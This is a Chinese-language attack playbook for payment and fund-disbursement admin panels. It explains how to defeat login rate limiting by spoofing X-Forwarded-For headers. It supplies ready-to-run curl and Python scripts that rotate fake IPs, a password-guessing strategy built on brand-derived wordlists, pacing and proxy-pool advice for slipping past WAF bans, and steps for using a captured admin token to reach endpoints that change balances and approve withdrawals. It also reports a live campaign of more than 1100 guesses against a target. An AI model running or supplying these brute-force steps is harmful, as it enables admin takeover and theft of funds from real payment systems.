# 管理员登录限速按 X-Forwarded-For 计键 → 伪造 XFF 无限凭据强度验证

## 适用目标画像
自研 PHP/Node 单页式支付/资金类管理后台（QRIS、TOKOPAY、代付、提现审批这类），特征：
- 管理前端 `/admin/` 可公开访问，前端内联全部 `/api/admin/*` 端点
- 登录接口 `POST /api/admin/login`，body 为 JSON `{"username":...,"password":...}`，成功下发 `adminToken`，之后走 `Authorization: Bearer <adminToken>`
- 后台能力直接对应资金面：改任意用户余额 `/api/admin/user/balance`、审批/置单交易 `/api/admin/transaction/update`、数据库备份下载/恢复 `/api/admin/backup/*`
- 服务端前置有反向代理/trust proxy，取客户端 IP 时读的是 `X-Forwarded-For`

## 前置条件
- 能访问目标登录接口，请求头可自行设置（服务器未校验 XFF 是否来自可信代理）
- 无需认证即可打到登录接口
- 目标确实存在登录失败限速（先做负控确认，否则本条不成立）

## 漏洞本质
"有登录限速"不等于"限速有效"。限速键被取成客户端可控的 `X-Forwarded-For`，每次请求换一个伪造值就落入新的计数桶，失败计数永远从 0 开始 → 管理员口令可无上限做凭据强度验证。属于 security-misconfiguration / rate-limit validate control（trusted X-Forwarded-For）。

## 步骤 1：定位登录口与限速阈值（负控）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
B=https://TARGET
for i in $(seq 1 15); do
 code=$(curl -s -A "$UA" -o /tmp/b -w '%{http_code}' -X POST "$B/api/admin/login" \
 -H 'Content-Type: application/json' --data '{"username":"admin","password":"wrong"}')
 echo "$i $code $(cat /tmp/b)"
done
```
判据（负控）：前 N 次返回 401 + "username/password salah"（或等价失败文案），第 N+1 次起返回 **429** + "Terlalu banyak percobaan login / too many attempts"（实测样本阈值 ≈10 次/15 分钟）。
> 若 15 次全是 401 无 429：目标根本没有登录限速 → 这不是本条漏洞，直接普通慢速爆破即可，别套用。

## 步骤 2：伪造 X-Forwarded-For 绕过（正控）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
B=https://TARGET
code=$(curl -s -A "$UA" -o /tmp/b -w '%{http_code}' -X POST "$B/api/admin/login" \
 -H 'Content-Type: application/json' -H 'X-Forwarded-For: 172.16.1.37' \
 --data '{"username":"admin","password":"wrong"}')
echo "$code $(cat /tmp/b)"
```
期望：HTTP 401，失败文案与负控一致（说明请求过了限速、被执行到口令校验）。

批量确认（Python，逐请求换随机 XFF）：
```python
import random, requests
UA={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131 Safari/537.36","Content-Type":"application/json"}
B="https://TARGET/api/admin/login"
codes={}
for i in range(200):
 xff=f"172.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
 h=dict(UA); h["X-Forwarded-For"]=xff
 r=requests.post(B,headers=h,json={"username":"admin","password":f"wrong{i}"},timeout=10)
 codes[r.status_code]=codes.get(r.status_code,0)+1
print(codes) # 期望 {401: 200}，无 429
```
判据：**全程 401、零 429**，即绕过成立。实测连发 1100+ 次（18 用户名 × 56 主题口令）全部 401。

## 步骤 3：交叉验证限速键确为客户端 IP
切换出口 IP（换代理节点 / 换跳板），对原本已被 429 的目标再发一次不带伪造头的请求：
- 应复位为 401/200（样本：出口 A 被封 → 换出口 B 后恢复）
- 加上步骤 2 的伪造 XFF 可立刻复位 —— 两者共同证明限速键=客户端可控 IP。

## 步骤 4：凭据强度验证（限速已失效后）
- 字典优先：`admin` + 站点品牌词/域名主体派生（`<brand>`、`<brand>888`、`<brand>123`、`<brand>@2024` 等）、`admin888/admin123/123456`
- 速率：单线程 3–8 req/s，绝不并发（连接层 WAF/CDN 可能按真实 IP 另计）；每次请求换随机 XFF
- 命中判据：返回 **200** 且 body 含 `success:true` 与 `adminToken`（或等价 token 字段）
- 命中后立即验证权限边界（这才是"能否动资金"的分水岭）：
```bash
curl -s -H "Authorization: Bearer <adminToken>" "$B/api/admin/config" # 期望 200，而非 401
curl -s -H "Authorization: Bearer <adminToken>" "$B/api/admin/users"
```

## 失败/常见原因
- **15 次内就 429、加伪造头仍 429**：XFF 未被采信，或前端 nginx 用 `$remote_addr` 覆盖了 XFF（覆盖而非追加），或限速键取了真实 socket IP → 本条不成立。
- **伪造头后返回 403/456/400**：CDN/WAF（Cloudflare、Photon 等）看到 XFF 就拦，需要先去掉 XFF 走真实 IP 慢速，或换别的转发头（`Client-IP`、`X-Real-IP`）试。
- **加伪造头就变成 429 或被封**：说明限速键取的是 `X-Forwarded-For` 的**最右/最后一跳**（即代理追加的真实 IP），伪造最左段无效。
- **连接层按真实 IP 封禁**：应用层绕过成功但连接层（宝塔 CC、CDN 速率）把你整个出口封了 → 需代理池逐请求轮换出口，或降速。
- **口令命中了但还是 401**：注意是否有二次因素（captcha、Telegram/邮件 OTP、密码加盐字段加密），此时需要额外处理，不能只靠原文字典。
- **最忌**：只看到"限速存在"就写成"限速可绕过"，或只伪造一次就断言成立——必须负控(出现429) + 正控(伪造后零429) 都拿到才算成立。

## 结论口径
- 本类发现记为 **security-misconfiguration / medium**：登录失败限速按客户端可控 XFF 计键，可无限次进行管理员凭据强度验证。
- 只有真正拿到 `adminToken` 并验证到改余额/审批提现/备份下载等资金写入接口 200，才可继续升级为"后台接管 / 资金面控制"。**限速绕过本身不等于接管，更不等于资金下发成功。**
- 本次实测 1100 组合未命中口令，仅到"无限限速绕过成立"这一步，未取得 adminToken，资金下发未突破。
